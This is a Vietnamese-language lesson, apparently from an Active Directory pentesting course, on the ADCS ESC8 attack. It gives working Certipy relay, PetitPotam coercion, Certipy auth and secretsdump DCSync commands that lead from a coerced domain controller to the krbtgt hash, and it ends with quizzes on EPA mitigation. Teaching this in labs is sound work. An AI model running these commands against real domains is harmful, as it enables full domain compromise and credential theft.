# 3. ADCS — ESC8 (NTLM relay to Web Enrollment)

<div class="muc-tieu">

**Sau bài này bạn sẽ:** hiểu ESC8 — chuyển tiếp xác thực NTLM của một máy (kể cả DC) tới giao diện Web Enrollment của CA để lấy chứng chỉ *của máy đó*, rồi dùng chứng chỉ ấy chiếm quyền.

</div>

## Hiểu: cơ chế ESC8

ESC1 cần một template cấu hình sai. ESC8 thì khác: nó khai thác việc **Web Enrollment (`/certsrv/`) chấp nhận xác thực NTLM** mà thường *không* bật bảo vệ chống relay (EPA). Ý tưởng:

1. Bạn **ép** (coerce) một máy nạn nhân — rất hay nhắm vào **Domain Controller** — tự gửi xác thực NTLM của *tài khoản máy* (`DC01$`) tới bạn.
2. Bạn **chuyển tiếp** (relay) xác thực đó tới `http://CA/certsrv/certfnsh.asp`, xin một chứng chỉ *với tư cách máy nạn nhân*.
3. CA cấp cho bạn chứng chỉ của `DC01$`. Có chứng chỉ của DC → bạn xin TGT của DC → **DCSync** → chiếm domain.

Mấu chốt: tài khoản máy (`DC01$`) là một danh tính AD có quyền cao (DC có quyền replication). Lấy được chứng chỉ của nó nghĩa là lấy được danh tính đó.

ESC8 là sự kết hợp của hai mảnh ghép lớn — **coerce** (ép xác thực) và **relay** (chuyển tiếp NTLM) — được trình bày kỹ ở [bài relay & coerce](/ad-nangcao/relay-coerce). Bài này tập trung vào cách ráp chúng lại cho ADCS.

## Làm: khai thác với Certipy

Certipy v5 gộp phần relay ADCS vào lệnh `relay`, lắng nghe và tự xin chứng chỉ khi có xác thực được chuyển tới.

### Bước 1 — Dựng relay tới Web Enrollment

```bash
# Nhắm lấy chứng chỉ cho DOMAIN CONTROLLER (dùng template DomainController)
certipy relay -target 'https://10.0.0.50' -template 'DomainController'

# Hoặc cho một tài khoản user (có thể bỏ -template)
certipy relay -target 'https://10.0.0.50'
```

- `-target 'https://10.0.0.50'` — địa chỉ máy chạy Web Enrollment (endpoint `/certsrv/certfnsh.asp`). Certipy sẽ in `[*] Targeting https://10.0.0.50/certsrv/certfnsh.asp (ESC8)` và lắng nghe trên cổng 445.
- `-template 'DomainController'` — template phù hợp khi mạo danh một DC (tài khoản máy).

::: tip Cổng 445 trên Linux
Relay nhận SMB trên cổng 445 (cổng đặc quyền). Trên Linux cần cho phép tiến trình thường bind cổng thấp:
```bash
echo 0 | sudo tee /proc/sys/net/ipv4/ip_unprivileged_port_start
```
:::

### Bước 2 — Ép nạn nhân xác thực tới relay

Ở một terminal khác, ép DC tự kết nối tới máy bạn (nơi `certipy relay` đang nghe). Chi tiết các cách coerce ở [bài sau](/ad-nangcao/relay-coerce); ví dụ với PetitPotam:

```bash
# Ép DC (10.0.0.100) xác thực về máy tấn công (nơi relay đang nghe)
python3 PetitPotam.py <IP_máy_tấn_công> 10.0.0.100
```

Khi DC "cắn câu", xác thực `DC01$` được relay tới CA, và Certipy lấy về `dc01.pfx` — chứng chỉ của DC.

### Bước 3 — Dùng chứng chỉ của DC

```bash
certipy auth -pfx 'dc01.pfx' -dc-ip '10.0.0.100'
# → TGT + NT hash của DC01$

# Có danh tính DC → DCSync lấy hash krbtgt/Administrator
export KRB5CCNAME=dc01.ccache
secretsdump.py -k -no-pass dc01.corp.local -just-dc-user krbtgt
```

## Vì sao ESC8 đáng sợ

- **Không cần template cấu hình sai.** Chỉ cần Web Enrollment bật NTLM mà thiếu EPA — một cấu hình *mặc định* rất phổ biến.
- **Nhắm thẳng DC.** Vì bạn ép được *máy tính* xác thực (coerce không cần mật khẩu của máy), bạn lấy được danh tính cao nhất mà không cần crack gì.
- **Chuỗi ngắn tới chiếm domain:** coerce → relay → cert của DC → DCSync.

## Chứng minh (Windows thật)

ESC8 cần một CA có Web Enrollment và một máy để coerce — tái hiện tốt trên GOAD hoặc các máy HTB có ADCS. Dựng `certipy relay`, coerce DC bằng PetitPotam, lấy `dc.pfx`, rồi `certipy auth`.

**Câu hỏi vì sao:** Vì sao ESC8 nhắm vào *tài khoản máy* của DC (`DC01$`) lại cho bạn chiếm cả domain, dù `DC01$` không phải là "Administrator"?

::: details Đáp án
Tài khoản máy của một Domain Controller vốn có **quyền replication** trên domain (vì DC phải đồng bộ dữ liệu với nhau). Có danh tính `DC01$` nghĩa là có quyền đó → thực hiện được **DCSync** để rút hash của `krbtgt` và Administrator. Nói cách khác, danh tính máy DC mạnh ngang Domain Admin về mặt lấy bí mật domain, dù nó không nằm trong nhóm Domain Admins. Đây cũng là lý do coerce DC đặc biệt nguy hiểm.
:::

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. ESC8 khác ESC1 ở điều kiện khai thác thế nào?</p>
<ul class="mcq-opts">
<li data-correct="true">ESC8 không cần template sai; chỉ cần Web Enrollment bật NTLM thiếu EPA, rồi coerce + relay</li>
<li>ESC8 cần Domain Admin sẵn</li>
<li>ESC8 chỉ chạy từ Windows</li>
<li>ESC8 không cần CA</li>
</ul>
<div class="mcq-exp">

ESC1 là lỗi template; ESC8 là lỗi relay — coerce một máy (thường DC) rồi chuyển tiếp xác thực.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. Vì sao EPA trên Web Enrollment chặn được ESC8?</p>
<ul class="mcq-opts">
<li>Vì EPA mã hóa mạnh hơn</li>
<li data-correct="true">Vì EPA gắn xác thực vào kênh TLS cụ thể, nên xác thực bị relay sang kênh khác không hợp lệ</li>
<li>Vì EPA tắt NTLM hoàn toàn</li>
<li>Vì EPA chặn mọi kết nối</li>
</ul>
<div class="mcq-exp">

Relay chỉ "chuyển thư"; EPA buộc xác thực phải đúng kênh nên bẻ gãy vai trò trung gian.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Vì sao chứng chỉ của <code>DC01$</code> dẫn tới chiếm cả domain?</p>
<ul class="mcq-opts">
<li>Vì DC01$ là Administrator</li>
<li>Vì nó mở khóa BitLocker của DC</li>
<li data-correct="true">Vì tài khoản máy DC có quyền replication → DCSync lấy hash krbtgt/Administrator</li>
<li>Vì nó tắt được Defender</li>
</ul>
<div class="mcq-exp">

Danh tính máy DC mạnh ngang Domain Admin về mặt rút bí mật domain, dù không nằm trong nhóm Domain Admins.

</div>
</div>

→ Tiếp theo: [4. NTLM relay & coerce](/ad-nangcao/relay-coerce)
